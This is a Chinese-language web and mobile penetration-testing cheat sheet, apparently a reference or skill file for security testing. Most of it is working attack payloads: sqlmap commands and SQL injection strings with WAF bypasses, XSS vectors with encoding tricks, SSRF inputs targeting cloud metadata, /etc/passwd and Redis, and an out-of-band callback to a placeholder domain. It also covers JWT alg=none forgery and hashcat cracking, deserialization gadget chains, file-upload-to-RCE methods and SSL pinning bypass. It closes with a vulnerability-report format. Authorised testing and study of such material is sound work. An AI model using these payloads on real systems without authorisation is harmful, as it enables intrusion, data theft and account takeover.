## Web 与移动

命中信号：SQLi、XSS、SSRF、XXE、反序列化、越权、文件上传、JWT、OAuth、APK 逆向。

### SQL 注入

```bash
sqlmap -u "http://TARGET/PATH?PARAM=1" --batch --level 3 --risk 2 --random-agent --dbs
# 布尔盲注手工确认
' AND 1=1 -- -     # 正常
' AND 1=2 -- -     # 异常
# 时间盲注
' AND SLEEP(3) -- -
# WAF 绕过：内联注释、大小写、URL 双重编码、分块传输
' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3-- -
```

### XSS

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<!-- 编码绕过：HTML 实体、JS unicode、双写、大小写 -->
<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)>
```

### SSRF

```
url=http://127.0.0.1:PORT/
url=http://169.254.169.254/latest/meta-data/
url=file:///etc/passwd
url=gopher://127.0.0.1:6379/_INFO
# 盲打：DNS 外带
url=http://OAST_DOMAIN/
# 绕过：十进制 IP、八进制、@ 混淆、重定向跳
url=http://2130706433/
url=http://127.1/
url=http://expected.com@127.0.0.1/
```

### 反序列化

- Java：`ysoserial` 生成 gadget 链，`URLDNS` 验证出网，`CommonsCollections` 走命令执行。
- PHP：`phpggc` 生成链，`phar://` 触发元数据反序列化。
- Python：`pickle`、`yaml.load`。
- .NET：`ysoserial.net` 的 `TypeConfuseDelegate`。

### JWT

```
# alg=none
{"alg":"none","typ":"JWT"}.{"admin":true}.
# kid 注入
# HS256 用公开的 RS256 公钥当密钥
hashcat -m 16500 jwt.txt WORDLIST
```

### 文件上传 → RCE

双扩展名、`.htaccess` 覆盖、`Content-Type` 伪造、图片马（在合法图片尾部追加 payload）、`phar://` 二次利用。

### 移动端

- `apktool d`、`jadx`、`frida` hook、`objection` 关 SSL pinning。
- 抓包：给 App 装用户证书 + 系统证书（Android 14 需要 Magisk 模块），或用 `r0capture` 在进程内抓。
- 常见坑：证书固定、双向认证、`WebView` 的 `addJavascriptInterface`。

### 输出形态

每条漏洞给：可复现的原始请求、响应里的证据片段、影响面（能读到什么、能改到什么）、分级、修复建议一条。
